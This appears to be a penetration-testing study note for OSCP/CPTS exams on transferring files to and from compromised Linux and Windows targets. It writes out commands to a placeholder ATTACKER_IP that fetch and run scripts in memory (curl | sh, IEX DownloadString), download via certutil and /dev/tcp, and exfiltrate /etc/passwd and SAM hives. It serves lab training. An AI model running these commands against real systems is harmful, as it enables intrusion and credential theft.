# File Transfers

On almost every box you'll need to move files: **enumeration scripts and exploits onto the target**, and **loot back to your machine** (hashes, configs, DB dumps, registry hives). Meterpreter has a built-in `upload`/`download`, but with a plain reverse shell you have to do it yourself — and on OSCP, a plain shell is what you'll usually have.

There are many methods because targets differ: one has `wget`, another only `curl`, another has a firewall blocking your HTTP server entirely. Learn several.

Related: [[post_exploitation]] · [[peas]] · [[ssh]] · HTB Academy's _File Transfers_ module goes much deeper.

> **Placeholders:** `ATTACKER_IP` = your VPN IP (`ip a show tun0`). Port `8000` below — use 80/443 if the target's outbound traffic is filtered.

---

## Pick a Method

|Situation|Method|
|---|---|
|Linux target with `wget` or `curl`|**Python HTTP server** → `wget` / `curl`|
|You have SSH credentials|**scp**|
|Windows target|**PowerShell** (`iwr`) → `certutil` → **SMB share**|
|Firewall blocks your server / no download tools|**base64** copy-paste|
|Getting files **back** to you|**SMB share**, **nc**, **scp**, or an **upload server**|
|Run a script without saving it|**In-memory** (`curl|

---

## 1. Serving Files from Your Machine

```bash
# ── ATTACKER MACHINE — in the folder holding your tools ───────
cd ~/tools
python3 -m http.server 8000
#   Serving HTTP on 0.0.0.0 port 8000 ...
```

The server log prints every request — a `200` line means the target fetched the file; **no line at all** means the target never reached you (wrong IP, firewall, wrong port).

---

## 2. Downloading on Linux

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
cd /tmp                                      # or /dev/shm if /tmp is noexec

wget http://ATTACKER_IP:8000/linpeas.sh
curl http://ATTACKER_IP:8000/linpeas.sh -o linpeas.sh     # -o = output file name
chmod +x linpeas.sh

# In-memory — nothing written to disk
curl -s http://ATTACKER_IP:8000/linpeas.sh | sh
```

**No wget or curl?** bash can open TCP connections itself:

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
exec 3<>/dev/tcp/ATTACKER_IP/8000
echo -e "GET /linpeas.sh HTTP/1.0\r\n\r\n" >&3
cat <&3 > linpeas.sh           # then delete the HTTP headers at the top of the file
```

**netcat** (no HTTP needed):

```bash
# ── TARGET MACHINE — receiver ──
nc -lvnp 9001 > linpeas.sh
# ── ATTACKER MACHINE — sender ──
nc -q 0 TARGET_IP 9001 < linpeas.sh        # -q 0: close when the file is sent
```

> **`/tmp` mounted `noexec`?** `mount | grep /tmp` — if it shows `noexec`, files there won't run. Use `/dev/shm`, your home dir, or pipe scripts to `sh`.

---

## 3. scp (with SSH credentials)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
scp linenum.sh user@TARGET_IP:/tmp/linenum.sh      # upload: local first, then remote
scp user@TARGET_IP:/etc/passwd ./passwd            # download: remote first, then local
```

The part after `:` is the path on the remote host. More options (ports, keys, sftp) → [[ssh]].

---

## 4. Downloading on Windows

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
iwr http://ATTACKER_IP:8000/winPEASx64.exe -OutFile C:\Windows\Temp\wp.exe     # Invoke-WebRequest
(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP:8000/nc.exe','C:\Windows\Temp\nc.exe')

# In-memory — load and run a script without saving it
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/PowerUp.ps1')
```

```powershell
# ── TARGET MACHINE (cmd) ──────────────────────────────────────
certutil -urlcache -split -f http://ATTACKER_IP:8000/nc.exe C:\Windows\Temp\nc.exe
powershell -c "iwr http://ATTACKER_IP:8000/nc.exe -OutFile C:\Windows\Temp\nc.exe"
```

> **certutil** is a signed Microsoft binary (a LOLBAS — see [[windows]]), but Defender now commonly flags `certutil -urlcache` downloads. Prefer PowerShell or SMB when AV is active.

> **Where to save:** `C:\Windows\Temp`, `C:\Users\Public`, or your own `%TEMP%` are writable by normal users. `C:\Temp` often doesn't exist.

### SMB share — best for Windows (both directions)

Windows speaks SMB natively, so a share on your box works without any download tool at all — and lets you copy loot **back**.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbserver.py share $(pwd) -smb2support
# Newer Windows blocks guest (anonymous) SMB access → add creds:
smbserver.py share $(pwd) -smb2support -username kali -password kali
```

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
copy \\ATTACKER_IP\share\winPEASx64.exe C:\Windows\Temp\     # download
\\ATTACKER_IP\share\winPEASx64.exe                           # or run it straight from the share

# If you set creds:
net use \\ATTACKER_IP\share /user:kali kali
copy C:\Windows\Temp\sam.hive \\ATTACKER_IP\share\           # UPLOAD loot back to you
```

---

## 5. base64 — When Nothing Else Gets Through

If a firewall blocks the target from reaching your server, you can still move a file as **text**: encode it, copy the string, paste it into the target's shell, decode it.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
base64 -w 0 shell                 # -w 0 = one long line, no wrapping
#   f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAA...<SNIP>...lIuy9iaW4vc2gAU0iJ51JXSInmDwU
```

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
echo 'f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAA...<SNIP>...' | base64 -d > shell
chmod +x shell
```

Windows equivalent:

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
[IO.File]::WriteAllBytes("C:\Windows\Temp\file.exe", [Convert]::FromBase64String("<base64>"))
```

> Works well for small files (scripts, small binaries). Very large pastes can get truncated by the terminal — **always validate** (next section).

---

## 6. Validating a Transfer

Two checks: is it the **right type** of file, and is it **byte-for-byte identical**?

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
file shell
#   shell: ELF 64-bit LSB executable, x86-64 ...   ← a binary, as expected
#   (if it says "ASCII text" or "HTML document", you saved an error page or the HTTP headers)
```

```bash
# ── ATTACKER MACHINE ──
md5sum shell
#   321de1d7e7c3735838890a72c9ae7d1d  shell
# ── TARGET MACHINE ──
md5sum shell
#   321de1d7e7c3735838890a72c9ae7d1d  shell     ← identical = transferred correctly
```

```powershell
# ── TARGET MACHINE (Windows) ──
Get-FileHash C:\Windows\Temp\file.exe -Algorithm MD5
certutil -hashfile C:\Windows\Temp\file.exe MD5
```

Also check the **architecture** matches the target (`uname -m` / `systeminfo` → x64 vs x86) — a valid file for the wrong arch still won't run.

---

## 7. Getting Files Back to You (exfiltration)

|From|Method|
|---|---|
|Linux, nc available|`nc -lvnp 9001 > loot.tgz` (you) · `nc -q 0 ATTACKER_IP 9001 < loot.tgz` (target)|
|Linux, SSH creds|`scp user@TARGET_IP:/path/loot .`|
|Linux, curl only|Upload server below|
|Windows|SMB share (section 4) — `copy file \\ATTACKER_IP\share\`|
|evil-winrm session|`download C:\path\file`|
|Anything, tiny file|`base64 -w0 file` on target → copy the text → `base64 -d` on your box|

**HTTP upload server** (accepts uploads):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
pip install uploadserver
python3 -m uploadserver 8000        # files land in the current dir

# ── TARGET MACHINE ────────────────────────────────────────────
curl -F 'files=@/etc/passwd' http://ATTACKER_IP:8000/upload
```

> Bundle many files first: `tar czf /tmp/loot.tgz /path/to/stuff` — one transfer, and you can check one hash.

---

## Exam Tips (CPTS / OSCP)

- **Watch your HTTP server log** — no request line means a network problem, not a target problem.
- **Validate with `file` + `md5sum`** before blaming the exploit.
- **SMB share is the Windows workhorse** — download, run from the share, and upload loot, all without a download tool.
- **`/tmp` noexec → `/dev/shm`.** **`C:\Temp` missing → `C:\Windows\Temp`.**
- **Clean up** what you transferred at the end, and list it in the report.